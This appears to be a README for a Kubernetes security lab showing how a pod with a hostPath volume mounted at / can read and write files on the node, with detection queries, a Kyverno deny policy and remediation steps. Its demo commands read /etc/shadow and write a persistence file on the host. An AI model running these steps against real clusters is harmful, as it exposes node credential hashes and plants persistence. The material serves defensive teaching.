# Demo 32: HostPath Volume Breakout + Node Cron Backdoor

## Overview

Demonstrates how a pod with a `hostPath` volume mounted at `/` can read and write arbitrary files on the Kubernetes node, including `/etc/shadow`, SSH keys, and cron configurations. This is one of the most common and dangerous Kubernetes misconfigurations.

## Attack Vector

When a pod mounts a `hostPath` volume with `path: /`, it gains full read/write access to the entire node filesystem. An attacker can:
1. Read sensitive files (`/etc/shadow`, kubelet credentials)
2. Write SSH authorized keys for persistent access
3. Install cron backdoors that survive pod deletion
4. Modify node binaries or systemd services

## Prerequisites

```bash
minikube start
```

## Running the Demo

```bash
# Run the automated attack script
bash attack.sh

# Or manually:
kubectl apply -f host-writer-pod.yaml
kubectl wait --for=condition=Ready pod/host-writer --timeout=60s

# Read host files
kubectl exec host-writer -- cat /host/etc/shadow | head -5
kubectl exec host-writer -- cat /host/etc/hostname

# Write a demo file to the host
kubectl exec host-writer -- sh -c 'echo "BACKDOOR" > /host/tmp/demo-backdoor.txt'

# Verify persistence: delete pod, file remains on host
kubectl delete pod host-writer
minikube ssh "cat /tmp/demo-backdoor.txt"  # still there!
```

## What This Proves

- `hostPath` volumes give unrestricted host filesystem access
- No privileged security context is needed (just the volume mount)
- Written files persist after pod deletion (true persistence)
- An attacker can establish multiple persistence mechanisms in seconds
- This is a real and common attack vector in misconfigured clusters

## Detection

```bash
# Find all pods using hostPath volumes
kubectl get pods -A -o json | jq '.items[] | select(.spec.volumes[]?.hostPath) | {name: .metadata.name, namespace: .metadata.namespace, paths: [.spec.volumes[] | select(.hostPath) | .hostPath.path]}'

# Check for pods mounting root filesystem
kubectl get pods -A -o json | jq '.items[] | select(.spec.volumes[]?.hostPath.path == "/") | .metadata.name'
```

## Remediation

1. **Use PodSecurityAdmission** (PSA) with `restricted` or `baseline` profile to block hostPath
2. **Use OPA/Gatekeeper** or **Kyverno** policies:
   ```yaml
   # Example Kyverno policy to deny hostPath
   apiVersion: kyverno.io/v1
   kind: ClusterPolicy
   metadata:
     name: deny-hostpath
   spec:
     rules:
     - name: deny-hostpath
       match:
         resources:
           kinds: ["Pod"]
       validate:
         message: "hostPath volumes are not allowed"
         pattern:
           spec:
             =(volumes):
             - X(hostPath): "null"
   ```
3. **Audit existing workloads** for hostPath usage
4. **Use ReadOnly mounts** at minimum if hostPath is truly required
5. **Restrict paths** — never allow mounting `/`

## Cleanup

```bash
bash cleanup.sh

# Also clean up demo files on the host (minikube):
minikube ssh "rm -f /tmp/demo-backdoor.txt"
```
